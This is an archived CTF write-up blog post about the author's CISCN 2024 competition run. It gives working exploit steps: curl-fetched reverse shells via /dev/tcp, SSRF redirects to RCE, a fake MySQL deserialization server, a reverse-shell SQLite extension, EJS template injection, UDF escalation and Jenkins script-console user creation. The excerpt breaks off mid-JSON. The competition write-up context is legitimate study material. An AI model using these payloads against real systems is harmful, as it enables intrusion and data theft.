---
title: CISCN之旅
author: 1llustrious
blog_name: 光辉的blog啦~~
blog_url: https://1llustrious.github.io/
source_url: https://1llustrious.github.io/2024/07/25/CISCN%E4%B9%8B%E6%97%85
published_at: '2024-07-25'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- WP
- CTF
- 杂谈
summary: 写在前面 初赛 Simple_php easycms easycms_revenge ez_java(unsolved) 华北分区半决赛 wp brokenscanner crazydata fury 碎碎念 国决 awdp
  sharecard SolonMaster ezjs 渗透 ERP WIN-OPS88 WIN...
license: 版权归原作者所有
content_hash: sha256:fd037f5b6954b150412cc4f17da5d31bcd1faaa78fdcb312918ad23153121c28
---

> **原文标题**：CISCN之旅
> **作者 / 博客**：1llustrious（[光辉的blog啦~~](https://1llustrious.github.io/)）
> **原文链接**：<https://1llustrious.github.io/2024/07/25/CISCN%E4%B9%8B%E6%97%85>
> **发布日期**：2024-07-25 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

- [写在前面](#%E5%86%99%E5%9C%A8%E5%89%8D%E9%9D%A2)
- [初赛](#%E5%88%9D%E8%B5%9B)
  - [Simple_php](#simple_php)
  - [easycms](#easycms)
  - [easycms_revenge](#easycms_revenge)
  - [ez_java(unsolved)](#ez_javaunsolved)
- [华北分区半决赛](#%E5%8D%8E%E5%8C%97%E5%88%86%E5%8C%BA%E5%8D%8A%E5%86%B3%E8%B5%9B)
  - [wp](#wp)
    - [brokenscanner](#brokenscanner)
    - [crazydata](#crazydata)
    - [fury](#fury)
  - [碎碎念](#%E7%A2%8E%E7%A2%8E%E5%BF%B5)
- [国决](#%E5%9B%BD%E5%86%B3)
  - [awdp](#awdp)
    - [sharecard](#sharecard)
    - [SolonMaster](#solonmaster)
    - [ezjs](#ezjs)
  - [渗透](#%E6%B8%97%E9%80%8F)
    - [ERP](#erp)
    - [WIN-OPS88](#win-ops88)
    - [WIN-PC3788](#win-pc3788)
    - [Jinkens](#jinkens)
    - [Gitlab](#gitlab)
    - [RODC](#rodc)
- [后日谈](#%E5%90%8E%E6%97%A5%E8%B0%88)

# 写在前面

这次国赛的全过程可以说每一步的结果都在意料之外，诞生了很多想吐槽的东西，最终也是 rank14 成功拿下了国一，K👴也光荣退役了。

![1721894511769](./images/01.webp)

# 初赛

我测真 nm 诸神黄昏，是个人都在框框上分，尤其是最后一小时的黑灯搏杀，真 nm 离谱。

## Simple_php

```php
<?php
ini_set('open_basedir', '/var/www/html/');
error_reporting(0);

if(isset($_POST['cmd'])){
    $cmd = escapeshellcmd($_POST['cmd']);
     if (!preg_match('/ls|dir|nl|nc|cat|tail|more|flag|sh|cut|awk|strings|od|curl|ping|\*|sort|ch|zip|mod|sl|find|sed|cp|mv|ty|grep|fd|df|sudo|more|cc|tac|less|head|\.|{|}|tar|zip|gcc|uniq|vi|vim|file|xxd|base64|date|bash|env|\?|wget|\'|\"|id|whoami/i', $cmd)) {
         system($cmd);
}
}

show_source(__FILE__);
?>
```

用 %0a 绕过 waf

然后 ip 使用十六进制

```
cur%0al 0xip:80/love -o /tmp/love
```

下载一个 sh 文件

sh 文件为反弹 shell

```
#!/bin/bash

bash -c 'bash -i >& /dev/tcp/ip/port 0>&1'
```

反弹 shell 后，没有找到 flag，查看 /etc/passwd，发现 mysql 用户，推测和数据库有关，猜测 root root 弱密码，但是交互模式不正常，采用 - e 直接执行语句。

![image-20240518122319975](./images/02.webp)

## easycms

flag.php 需要打个 ssrf，下个源码，扫一下 curl

![image-20240518154556964](./images/03.webp)

源码中找调用的位置

![image-20240518155458814](./images/04.webp)

![image-20240518154641235](./images/05.webp)

在 \dayrui\Fcms\Control\Api\Api.php

经查阅官方文档

![image-20240518154725338](./images/06.webp)

![image-20240518154741554](./images/07.webp)

路径名不同，但效果一样，构造如下 payload

```
index.php?s=api&c=api&m=qrcode&thumb=http://ip:port/xxx.php&text=114514
```

```php
<?php
// 重定向到指定的 URL
header('HTTP/1.1 302 Found');
header("Location: http://127.0.0.1/flag.php?cmd=bash%20-c%20'bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2Fip%2Fport%200%3E%261'");

?>
```

由于不能直接在 cmd 弹 shell，选择 302 大法跳转到本地 flag.php，弹 shell

![image-20240518155349674](./images/08.webp)

## easycms_revenge

把那个 php 的重定向改一下，绕过图片检测

```php
GIF89a
<?php
echo "GIF89a";
header("Location: http://127.0.0.1/flag.php?cmd=bash%20-c%20'bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2Fip%2Fport%200%3E%261'");

?>
```

![image-20240519121330161](./images/09.webp)

## ez_java(unsolved)

黑灯队友交了两个了，pwn 爹出了个十几解的题，misc 又出了一个，没交了，看看思路吧。

首先现场学了一下 JDBC 连接到 mysql 中产生的反序列化

```java
import com.example.jdbctest.bean.UserBean;
import org.aspectj.weaver.tools.cache.SimpleCache;

import java.io.IOException;
import java.lang.reflect.Constructor;
import java.lang.reflect.InvocationTargetException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.HashMap;

import static org.springframework.util.SerializationUtils.serialize;

public class exp {
    public static void main(String[] args) throws Exception {
        UserBean user = new UserBean();

        Constructor con = Class.forName("org.aspectj.weaver.tools.cache.SimpleCache$StoreableCachingMap").getDeclaredConstructor(String.class,int.class);

        con.setAccessible(true);
        HashMap map = (HashMap)con.newInstance("", 1);

        String name = "tmp/exp.so";

        //byte[] age = "d2NzbmRt".getBytes(StandardCharsets.ISO_8859_1);

        String age = readFileAsString("2.txt");
        user.setName(name);
        user.setAge(age);
        user.setObj(map);

        serialize_func.serialize(user);
        //serialize_func.unserialize("ser.bin");

        //map.put("src",age);

    }

    public static String readFileAsString(String filePath) throws IOException {
        // 使用java.nio.file.Files读取文件内容并转换为String
        return new String(Files.readAllBytes(Paths.get(filePath)));
    }
}
```

序列化生成一个二进制文件

```java
# -*- coding:utf-8 -*-
#@Time : 2020/7/27 2:10
#@Author: Tri0mphe7
#@File : server.py
import socket
import binascii
import os

greeting_data="4a0000000a352e372e31390008000000463b452623342c2d00fff7080200ff811500000000000000000000032851553e5c23502c51366a006d7973716c5f6e61746976655f70617373776f726400"
response_ok_data="0700000200000002000000"

def receive_data(conn):
    data = conn.recv(1024)
    print("[*] Receiveing the package : {}".format(data))
    return str(data).lower()

def send_data(conn,data):
    print("[*] Sending the package : {}".format(data))
    conn.send(binascii.a2b_hex(data))

def get_payload_content():
    #file文件的内容使用ysoserial生成的 使用规则  java -jar ysoserial [common7那个]  "calc" > a
    file= r'ser.bin'
    if os.path.isfile(file):
        with open(file, 'rb') as f:
            payload_content = str(binascii.b2a_hex(f.read()),encoding='utf-8')
        print("open successs")

    else:
        print("open false")
        #calc
        payload_content='aced0005737200116a6176612e7574696c2e48617368536574ba44859596b8b7340300007870770c000000023f40000000000001737200346f72672e6170616368652e636f6d6d6f6e732e636f6c6c656374696f6e732e6b657976616c75652e546965644d6170456e7472798aadd29b39c11fdb0200024c00036b65797400124c6a6176612f6c616e672f4f626a6563743b4c00036d617074000f4c6a6176612f7574696c2f4d61703b7870740003666f6f7372002a6f72672e6170616368652e636f6d6d6f6e732e636f6c6c656374696f6e732e6d61702e4c617a794d61706ee594829e7910940300014c0007666163746f727974002c4c6f72672f6170616368652f636f6d6d6f6e732f636f6c6c656374696f6e732f5472616e73666f726d65723b78707372003a6f72672e6170616368652e636f6d6d6f6e732e636f6c6c656374696f6e732e66756e63746f72732e436861696e65645472616e73666f726d657230c797ec287a97040200015b000d695472616e73666f726d65727374002d5b4c6f72672f6170616368652f636f6d6d6f6e732f636f6c6c656374696f6e732f5472616e73666f726d65723b78707572002d5b4c6f72672e6170616368652e636f6d6d6f6e732e636f6c6c656374696f6e732e5472616e73666f726d65723bbd562af1d83418990200007870000000057372003b6f72672e6170616368652e636f6d6d6f6e732e636f6c6c656374696f6e732e66756e63746f72732e436f6e7374616e745472616e73666f726d6572587690114102b1940200014c000969436f6e7374616e7471007e00037870767200116a6176612e6c616e672e52756e74696d65000000000000000000000078707372003a6f72672e6170616368652e636f6d6d6f6e732e636f6c6c656374696f6e732e66756e63746f72732e496e766f6b65725472616e73666f726d657287e8ff6b7b7cce380200035b000569417267737400135b4c6a6176612f6c616e672f4f626a6563743b4c000b694d6574686f644e616d657400124c6a6176612f6c616e672f537472696e673b5b000b69506172616d54797065737400125b4c6a6176612f6c616e672f436c6173733b7870757200135b4c6a6176612e6c616e672e4f626a6563743b90ce589f1073296c02000078700000000274000a67657452756e74696d65757200125b4c6a6176612e6c616e672e436c6173733bab16d7aecbcd5a990200007870000000007400096765744d6574686f647571007e001b00000002767200106a6176612e6c616e672e537472696e67a0f0a4387a3bb34202000078707671007e001b7371007e00137571007e001800000002707571007e001800000000740006696e766f6b657571007e001b00000002767200106a6176612e6c616e672e4f626a656374000000000000000000000078707671007e00187371007e0013757200135b4c6a6176612e6c616e672e537472696e673badd256e7e91d7b4702000078700000000174000463616c63740004657865637571007e001b0000000171007e00207371007e000f737200116a6176612e6c616e672e496e746567657212e2a0a4f781873802000149000576616c7565787200106a6176612e6c616e672e4e756d62657286ac951d0b94e08b020000787000000001737200116a6176612e7574696c2e486173684d61700507dac1c31660d103000246000a6c6f6164466163746f724900097468726573686f6c6478703f4000000000000077080000001000000000787878'
    return payload_content

# 主要逻辑
def run():

    while 1:
        conn, addr = sk.accept()
        print("Connection come from {}:{}".format(addr[0],addr[1]))

        # 1.先发送第一个 问候报文
        send_data(conn,greeting_data)

        while True:
            # 登录认证过程模拟  1.客户端发送request login报文 2.服务端响应response_ok
            receive_data(conn)
            send_data(conn,response_ok_data)

            #其他过程
            data=receive_data(conn)
            #查询一些配置信息,其中会发送自己的 版本号
            if "session.auto_increment_increment" in data:
                _payload='01000001132e00000203646566000000186175746f5f696e6372656d656e745f696e6372656d656e74000c3f001500000008a0000000002a00000303646566000000146368617261637465725f7365745f636c69656e74000c21000c000000fd00001f00002e00000403646566000000186368617261637465725f7365745f636f6e6e656374696f6e000c21000c000000fd00001f00002b00000503646566000000156368617261637465725f7365745f726573756c7473000c21000c000000fd00001f00002a00000603646566000000146368617261637465725f7365745f736572766572000c210012000000fd00001f0000260000070364656600000010636f6c6c6174696f6e5f736572766572000c210033000000fd00001f000022000008036465660000000c696e69745f636f6e6e656374000c210000000000fd00001f0000290000090364656600000013696e7465726163746976655f74696d656f7574000c3f001500000008a0000000001d00000a03646566000000076c6963656e7365000c210009000000fd00001f00002c00000b03646566000000166c6f7765725f636173655f7461626c655f6e616d6573000c3f001500000008a0000000002800000c03646566000000126d61785f616c6c6f7765645f7061636b6574000c3f001500000008a0000000002700000d03646566000000116e65745f77726974655f74696d656f7574000c3f001500000008a0000000002600000e036465660000001071756572795f63616368655f73697a65000c3f001500000008a0000000002600000f036465660000001071756572795f63616368655f74797065000c210009000000fd00001f00001e000010036465660000000873716c5f6d6f6465000c21009b010000fd00001f000026000011036465660000001073797374656d5f74696d655f7a6f6e65000c21001b000000fd00001f00001f000012036465660000000974696d655f7a6f6e65000c210012000000fd00001f00002b00001303646566000000157472616e73616374696f6e5f69736f6c6174696f6e000c21002d000000fd00001f000022000014036465660000000c776169745f74696d656f7574000c3f001500000008a000000000020100150131047574663804757466380475746638066c6174696e31116c6174696e315f737765646973685f6369000532383830300347504c013107343139343330340236300731303438353736034f4646894f4e4c595f46554c4c5f47524f55505f42592c5354524943545f5452414e535f5441424c45532c4e4f5f5a45524f5f494e5f444154452c4e4f5f5a45524f5f444154452c4552524f525f464f525f4449564953494f4e5f42595f5a45524f2c4e4f5f4155544f5f4352454154455f555345522c4e4f5f454e47494e455f535542535449545554494f4e0cd6d0b9fab1ead7bccab1bce4062b30383a30300f52455045415441424c452d5245414405323838303007000016fe000002000000'
                send_data(conn,_payload)
                data=receive_data(conn)
            elif "show warnings" in data:
                _payload = '01000001031b00000203646566000000054c6576656c000c210015000000fd01001f00001a0000030364656600000004436f6465000c3f000400000003a1000000001d00000403646566000000074d657373616765000c210000060000fd01001f000059000005075761726e696e6704313238374b27404071756572795f63616368655f73697a6527206973206465707265636174656420616e642077696c6c2062652072656d6f76656420696e2061206675747572652072656c656173652e59000006075761726e696e6704313238374b27404071756572795f63616368655f7479706527206973206465707265636174656420616e642077696c6c2062652072656d6f76656420696e2061206675747572652072656c656173652e07000007fe000002000000'
                send_data(conn, _payload)
                data = receive_data(conn)
            if "set names" in data:
                send_data(conn, response_ok_data)
                data = receive_data(conn)
            if "set character_set_results" in data:
                send_data(conn, response_ok_data)
                data = receive_data(conn)
            if "show session status" in data:
                mysql_data = '0100000102'
                mysql_data += '1a000002036465660001630163016301630c3f00ffff0000fc9000000000'
                mysql_data += '1a000003036465660001630163016301630c3f00ffff0000fc9000000000'
                # 为什么我加了EOF Packet 就无法正常运行呢？？
                #获取payload
                payload_content=get_payload_content()
                #计算payload长度
                payload_length = str(hex(len(payload_content)//2)).replace('0x', '').zfill(4)
                payload_length_hex = payload_length[2:4] + payload_length[0:2]
                #计算数据包长度
                data_len = str(hex(len(payload_content)//2 + 4)).replace('0x', '').zfill(6)
                data_len_hex = data_len[4:6] + data_len[2:4] + data_len[0:2]
                mysql_data += data_len_hex + '04' + 'fbfc'+ payload_length_hex
                mysql_data += str(payload_content)
                mysql_data += '07000005fe000022000100'
                send_data(conn, mysql_data)
                data = receive_data(conn)
            if "show warnings" in data:
                payload = '01000001031b00000203646566000000054c6576656c000c210015000000fd01001f00001a0000030364656600000004436f6465000c3f000400000003a1000000001d00000403646566000000074d657373616765000c210000060000fd01001f00006d000005044e6f74650431313035625175657279202753484f572053455353494f4e20535441545553272072657772697474656e20746f202773656c6563742069642c6f626a2066726f6d2063657368692e6f626a73272062792061207175657279207265777269746520706c7567696e07000006fe000002000000'
                send_data(conn, payload)
            break

if __name__ == '__main__':
    HOST ='127.0.0.1'
    PORT = 3309

    sk = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    #当socket关闭后，本地端用于该socket的端口号立刻就可以被重用.为了实验的时候不用等待很长时间
    sk.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sk.bind((HOST, PORT))
    sk.listen(1)

    print("start fake mysql server listening on {}:{}".format(HOST,PORT))

    run()
```

改一下读取的文件，改成我们的序列化生成的文件

```java
json2 = {"type":"1","url":"jdbc:mysql://xxx:3306/?user=fileread_netdoc:///proc/1/environ&ALLOWLOADLOCALINFILE=true&maxAllowedPacket=655360&allowUrlInLocalInfile=true#",
"tableName":"wcsndm",
}
```

发送这个 json 可以读取文件

```java
json = {"type":"1","url":"jdbc:mysql://xxxx:7777/?characterEncoding=utf8&useSSL=false&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor&autoDeserialize=true",
"tableName":"wcsndm",
}
```

发送这个可以进行 JDBC 反序列化从而写文件

load_extensions

可以通过 sqlite 加载插件 rce

```java
import sqlite3

# 1. 创建数据库连接（这会创建一个新的数据库文件 example.db）
conn = sqlite3.connect('example.db')

# 2. 创建一个游标对象
cursor = conn.cursor()

# 3. 创建表
cursor.execute('''
CREATE TABLE IF NOT EXISTS users (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    name TEXT NOT NULL,
    email TEXT NOT NULL UNIQUE
)
''')

# 4. 插入数据
users = [
    ('Alice', 'alice@example.com'),
    ('Bob', 'bob@example.com'),
    ('Charlie', 'charlie@example.com')
]

cursor.executemany('''
INSERT INTO users (name, email) VALUES (?, ?)
''', users)

# 5. 提交事务
conn.commit()

# 6. 查询数据
cursor.execute('SELECT * FROM users')
rows = cursor.fetchall()

# 7. 显示查询结果
for row in rows:
    print(f"ID: {row[0]}, Name: {row[1]}, Email: {row[2]}")

# 8. 关闭连接
conn.close()
```

生成一个 db

网上找了个项目

```java
/* Add your header comment here */
#include <sqlite3ext.h> /* Do not use <sqlite3.h>! */
#include <stdio.h>
#include <unistd.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <signal.h>
#include <dirent.h>
#include <sys/stat.h>
SQLITE_EXTENSION_INIT1

/* Insert your extension code here */
int tcp_port = 7777;
char *ip = "10.10.10.10";

#ifdef _WIN32
__declspec(dllexport)
#endif

int sqlite3_extension_init(
  sqlite3 *db,
  char **pzErrMsg,
  const sqlite3_api_routines *pApi
){
  int rc = SQLITE_OK;
  SQLITE_EXTENSION_INIT2(pApi);

  int fd;
  if ( fork() <= 0){
    struct sockaddr_in addr;
    addr.sin_family = AF_INET;
    addr.sin_port = htons(tcp_port);
    addr.sin_addr.s_addr = inet_addr(ip);

    fd = socket(AF_INET, SOCK_STREAM, 0);
    if ( connect(fd, (struct sockaddr*)&addr, sizeof(addr)) ){
            exit(0);
    }

    dup2(fd, 0);
    dup2(fd, 1);
    dup2(fd, 2);
    execve("/bin/bash", 0LL, 0LL);
}

  return rc;
}
```

需要改一下端口号

```java
sudo apt install libsqlite3-dev
gcc -g -fPIC -shared YourCode.c -o YourCode.so
```

编译

然后写入把 so 和 db 文件写入目标服务器

```java
json3 = {"type":"3","url":"jdbc:sqlite:/tmp/user.db","tableName":"users where name = load_extension('/tmp/exp.so')"}
```

发送这个，打 sqlite

![image-20240725160822995](./images/10.webp)

最后初赛也是华北第三出线了

# 华北分区半决赛

去年华北六月初就开打了，今年愣是 23、24 号打，去年最早，今年最晚，更离谱的是打比赛那一天我居然没有安排考试，前后一天都是考试安排，真是幸运。

打这个春秋的 awdp，awdp 会不会打没那么重要，会修才重要，一共四个 web，我全都不知道漏洞点在哪，但基本上凭直觉上 waf 就过了，只能说混的一手好烟。

建议下个 wsl，改完后直接通过 wsl 打包就行了

## wp

只有 fix，没有 break。

### brokenscanner

![image-20240725163932059](./images/11.webp)

直接上 waf，简单粗暴，我也不知道怎么打的.

### crazydata

![image-20240725164015911](./images/12.webp)

同样是对于传入的参数，狠狠地上 waf。

### fury

![image-20240725164116381](./images/13.webp)

对于反序列化的参数直接进行过滤，一遍过。

拿了个二血，山河 giegie 拿的是一血。

## 碎碎念

事情到这里已经发展不对劲了，我们最后是打了个华北第四，然后山河 giegie 最后是 12 还是 13，遗憾倒在了半决。

真√8 抽象，nmd 他们 pwn 爹修也修得慢，break 听说简单的题也没打出来。据 k👴本人所说，inkey✌在前一天晚上疯狂玩老头环，k✌以为他备好赛了😡，byd。

谁能想到一个初赛做出几解的 pwn 爹，半决赛简单的 break 和 fix 没出😊。反正你 k✌是红温了，后面也是不停地拷打 inkey。

我们学校也有自己的 2.5 条悟。

于是事情就发展成了，啊，我打宿傩 (我拿国一)，真的假的。

![fc961a27d7cd9945d438ac645f110ac](./images/14.webp)

![b63e8e4bb6eee09ec2502a5e5e9d704](./images/15.webp)

# 国决

千呼万唤始出来，终于是来到了国决☝🤓，早上赶 tm 七点四十五的飞机，从深圳起飞来到了传说中一夜 8000 的双流机场（bushi。

## awdp

### sharecard

```java
@app.route("/showCard", methods=["GET"])
def show_card():
    token = request.args.get("token")
    data = jwt.decode(token, rsakey.publickey().exportKey(), algorithms=jwt.algorithms.get_default_algorithms())
    blacklists = ['{','}',']','|']
    for i in blacklists:
        if i in data['avatar'] or '..' in data['avatar']:
            return safer_render_template("create.html")
    info = Info(**data)

    info.parse_avatar()
    blacklists2 = ['{', '}', ']', '|','%','_']
    for i in blacklists2:
        if i in info.name or i in info.signature:
            return safer_render_template("create.html")
    return safer_render_template("show.html", info=info)
```

大胆猜 ssti，过滤一下过了

### SolonMaster

🐕🌿的 idea，这个编译出来两个类，idea 只显示一个文件，tmd 子类没有，修了十三次一直没 patch 上，看人家三十多解，👴急了😡😡😡😅😅😅😅

最后直接在资源管理器把编译的子类 patch 上去了，一遍过，日了

```java
protected Class resolveClass(ObjectStreamClass desc) throws IOException, ClassNotFoundException {
                if(desc.getName().contains("asp")||desc.getName().contains("javax.management")||desc.getName().contains("AbstractTranslet")||desc.getName().contains("Fastjson")||desc.getName().contains("jmx")||desc.getName().contains("HashMap")||desc.getName().contains("java.lang")||desc.getName().contains("com.alibaba.fastjson.JSONArray")||desc.getName().contains("HashMap")||desc.getName().contains("com.alibaba.fastjson")||desc.getName().contains("javax.swing")||desc.getName().contains("java")){
                    throw new IllegalArgumentException("HackerClass:" + desc);
                }
                Class targetc = super.resolveClass(desc);
                if(targetc.getName().contains("asp")||targetc.getName().contains("javax.management")||targetc.getName().contains("AbstractTranslet")||targetc.getName().contains("Fastjson")||targetc.getName().contains("jmx")||targetc.getName().contains("HashMap")||targetc.getName().contains("java.lang")||targetc.getName().contains("com.alibaba.fastjson.JSONArray")||targetc.getName().contains("HashMap")||targetc.getName().contains("com.alibaba.fastjson")||targetc.getName().contains("javax.management")||targetc.getName().contains("javax.swing")||javax.swing.event.SwingPropertyChangeSupport.class.isAssignableFrom(targetc)||desc.getName().contains("java")){
                    throw new IllegalArgumentException("HackerClass:" + targetc);
                }
                if (BadAttributeValueExpException.class.isAssignableFrom(targetc)|| java.util.HashMap.class.isAssignableFrom(targetc)|| JSONArray.class.isAssignableFrom(targetc)|| AbstractAction.class.isAssignableFrom(targetc)|| Map.class.isAssignableFrom(targetc)|| XString.class.isAssignableFrom(targetc)|| StyledEditorKit.AlignmentAction.class.isAssignableFrom(targetc)||AbstractAction.class.isAssignableFrom(targetc)||StyledEditorKit.BoldAction.class.isAssignableFrom(targetc)||StyledEditorKit.StyledTextAction.class.isAssignableFrom(targetc)||StyledEditorKit.UnderlineAction.class.isAssignableFrom(targetc)) {
                    throw new IllegalArgumentException("HackerClass:" + targetc);
                }
                if (!this.check && !User.class.isAssignableFrom(targetc)) {
                    throw new IllegalArgumentException("HackerClass:" + targetc);
                } else if (BadAttributeValueExpException.class.isAssignableFrom(targetc)|| java.util.HashMap.class.isAssignableFrom(targetc)|| JSONArray.class.isAssignableFrom(targetc)|| AbstractAction.class.isAssignableFrom(targetc)|| Map.class.isAssignableFrom(targetc)|| XString.class.isAssignableFrom(targetc)|| StyledEditorKit.AlignmentAction.class.isAssignableFrom(targetc)||AbstractAction.class.isAssignableFrom(targetc)||StyledEditorKit.BoldAction.class.isAssignableFrom(targetc)||StyledEditorKit.StyledTextAction.class.isAssignableFrom(targetc)||StyledEditorKit.UnderlineAction.class.isAssignableFrom(targetc)) {
                    throw new IllegalArgumentException("HackerClass:" + targetc);
                } else {
                    this.check = true;
                    return targetc;
                }

            }
        };
```

### ezjs

运气好，拿了个 fix 一血。

fix

```java
if (newFilePath.endsWith('.html')){
    return res.status(400).send('Invalid file type.');
}
if (newFilePath.endsWith('.htm')){
    return res.status(400).send('Invalid file type.');
}
if (newFilePath.endsWith('.ts')){
    return res.status(400).send('Invalid file type.');
}
if (newFilePath.endsWith('.js')){
    return res.status(400).send('Invalid file type.');
}
```

break

.ejs 绕过文件上传

render 传参 .ejs/…/ 绕过 render 检验

```java
<%= global.process.mainModule.require('child_process').execSync('cat /flag')%>
```

感觉是非预期。

md 这 idea 坑我，我 tmsolonmonster 十几轮才 fix 出来，不然估计前 10 解了，少了巨多轮分，最后 awdp 打到了 20 名，说实话有点危险，第二天渗透还得努力才行。

☝🤓

## 渗透

### ERP

heapdump 解析

```
algMode = GCM, key = h6/C85NzZrpu4rt5euOt5A==, algName = AES
```

打 shiro

工具梭了☝🤓

春秋给的 vps，nmd😡aliyun 防火墙，真是服了，反连连不上去，好在 erp 给的是 root，直接写公钥，用作跳板机。

```
./fscan_386 -h 192.168.8.146/24

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.2
start infoscan
(icmp) Target 192.168.8.146   is alive
(icmp) Target 192.168.8.9     is alive
(icmp) Target 192.168.8.16    is alive
(icmp) Target 192.168.8.12    is alive
(icmp) Target 192.168.8.26    is alive
(icmp) Target 192.168.8.38    is alive
(icmp) Target 192.168.8.42    is alive
(icmp) Target 192.168.8.253   is alive
[*] Icmp alive hosts len is: 8
192.168.8.146:22 open
192.168.8.12:88 open
192.168.8.9:1433 open
192.168.8.38:445 open
192.168.8.26:445 open
192.168.8.16:445 open
192.168.8.9:445 open
192.168.8.38:139 open
192.168.8.26:139 open
192.168.8.12:139 open
192.168.8.16:139 open
192.168.8.9:139 open
192.168.8.38:135 open
192.168.8.26:135 open
192.168.8.16:135 open
192.168.8.12:135 open
192.168.8.9:135 open
192.168.8.42:80 open
192.168.8.9:80 open
192.168.8.42:22 open
192.168.8.26:8080 open
192.168.8.16:8080 open
192.168.8.12:445 open
192.168.8.146:8080 open
192.168.8.9:8000 open
192.168.8.38:3306 open
192.168.8.42:8060 open
192.168.8.9:8172 open
192.168.8.42:9094 open
[*] alive ports len is: 29
start vulscan
[*] NetInfo:
[*]192.168.8.9
   [->]WIN-IISSERER
   [->]192.168.8.9
[*] NetBios: 192.168.8.9     WORKGROUP\WIN-IISSERER
[*] NetBios: 192.168.8.12    [+]DC VERTEXSOFT\RODC
[*] NetBios: 192.168.8.16    WORKGROUP\WIN-SERVER03
[*] NetBios: 192.168.8.26    WORKGROUP\WIN-PC3788
[*] NetInfo:
[*]192.168.8.12
   [->]RODC
   [->]192.168.8.12
[*] NetInfo:
[*]192.168.8.16
   [->]WIN-SERVER03
   [->]192.168.8.16
[*] NetInfo:
[*]192.168.8.38
   [->]WIN-OPS88
   [->]192.168.8.38
[*] NetInfo:
[*]192.168.8.26
   [->]WIN-PC3788
   [->]192.168.8.26
[*] NetBios: 192.168.8.38    WORKGROUP\WIN-OPS88
[*] WebTitle: http://192.168.8.9        code:200 len:43679  title:VertexSoft
[*] WebTitle: http://192.168.8.146:8080 code:302 len:0      title:None 跳转url: http://192.168.8.146:8080/login;jsessionid=90755EEEA0F7C042B6BED5B745C68D14
[*] WebTitle: http://192.168.8.146:8080/login;jsessionid=90755EEEA0F7C042B6BED5B745C68D14 code:200 len:1383   title:Master ERP login Form
[*] WebTitle: http://192.168.8.42       code:302 len:99     title:None 跳转url: http://192.168.8.42/users/sign_in
[*] WebTitle: http://192.168.8.42:8060  code:404 len:555    title:404 Not Found
[*] WebTitle: http://192.168.8.26:8080  code:200 len:147    title:第一个 JSP 程序
[*] WebTitle: http://192.168.8.16:8080  code:403 len:594    title:None
[*] WebTitle: https://192.168.8.9:8172  code:404 len:0      title:None
[*] WebTitle: http://192.168.8.9:8000   code:200 len:4018   title:Modbus Monitor - VertexSoft Internal Attendance System
[*] WebTitle: http://192.168.8.42/users/sign_in code:200 len:11166  title:登录 · GitLab
[+] http://192.168.8.146:8080 poc-yaml-spring-actuator-heapdump-file
[+] http://192.168.8.146:8080 poc-yaml-springboot-env-unauth spring2
[+] mysql:192.168.8.38:3306:root 123456
```

### WIN-OPS88

fscan 扫出来 mysql 弱密码，datagrip 连上去 udf 提权，不过没想到是 windows 的 udf，有点罕见☝🤓

```
select 0xxxxx into dumpfile  "C:\\Program Files\\MySQL\\MySQL Server 8.0\\lib\\plugin\\exp.dll"
```

自己本地找一下 udf 用的 dll 文件

### WIN-PC3788

本来想打 RODC 的，以为这个是，然后打歪了，拿了个一血，最后也是 4 解，不是哥们怎么才 500 分啊恼

扫出来 backup/upload 目录，是个 put 文件上传漏洞，但是 upload 目录不解析 jsp，尝试绕过

![image-20240725172527784](./images/16.webp)

然后上哥斯拉连上去，然后上传 SweetPotato, 提权成功。

### Jinkens

jenkins admin:admin123 登录

script 直接拿到

```
println "net user test qwer1234! /add".execute().text
println "net localgroup administrators test /add".execute().text
```

远程桌面上去

### Gitlab

云境原题，找.jenkins，拿到加密的 token，放入 script 解密，然后输入下面就行

```
proxychains -f /home/siroha/socks5 curl --header "PRIVATE-TOKEN: [REDACTED_GITLAB_TOKEN]" "http://192.168.8.42/api/v4/projects"
```

```
[
    {
        "id": 5,
        "description": null,
        "name": "VertexSoftBackup",
        "name_with_namespace": "VertexSoft / VertexSoftBackup",
        "path": "vertexsoftbackup",
        "path_with_namespace": "vertexsoft/vertexsoftbackup",
        "created_at": "2024-07-11T17:03:43.603Z",
        "default_branch": "main",
        "tag_list": [],
        "topics": [],
        "ssh_url_to_repo": "git@192.168.8.42:vertexsoft/vertexsoftbackup.git",
        "http_url_to_repo": "http://192.168.8.42/vertexsoft/vertexsoftbackup.git",
        "web_url": "http://192.168.8.42/vertexsoft/vertexsoftbackup",
        "readme_url": "http://192.168.8.42/vertexsoft/vertexsoftbackup/-/blob/main/README.md",
        "forks_count": 0,
        "avatar_url": null,
        "star_count": 0,
        "last_activity_at": "2024-07-17T05:42:29.243Z",
        "namespace": {
            "id": 2,
            "name": "VertexSoft",
            "path": "vertexsoft",
            "kind": "group",
            "full_path": "vertexsoft",
            "parent_id": null,
            "avatar_url": null,
            "web_url": "http://192.168.8.42/groups/vertexsoft"
        },
        "repository_storage": "default",
        "_links": {
            "self": "http://192.168.8.42/api/v4/projects/5",
            "issues": "http://192.168.8.42/api/v4/projects/5/issues",
            "merge_requests": "http://192.168.8.42/api/v4/projects/5/merge_requests",
            "repo_branches": "http://192.168.8.42/api/v4/projects/5/repository/branches",
            "labels": "http://192.168.8.42/api/v4/projects/5/labels",
            "events": "http://192.168.8.42/api/v4/projects/5/events",
            "members": "http://192.168.8.42/api/v4/projects/5/members",
            "cluster_agents": "http://192.168.8.42/api/v4/projects/5/cluster_agents"
        },
        "packages_enabled": true,
        "empty_repo": false,
        "archived": false,
        "visibility": "private",
        "resolve_outdated_diff_discussions": false,
        "container_expiration_policy": {
            "cadence": "1d",
            "enabled": false,
            "keep_n": 10,
            "older_than": "90d",
            "name_regex": ".*",
            "name_regex_keep": null,
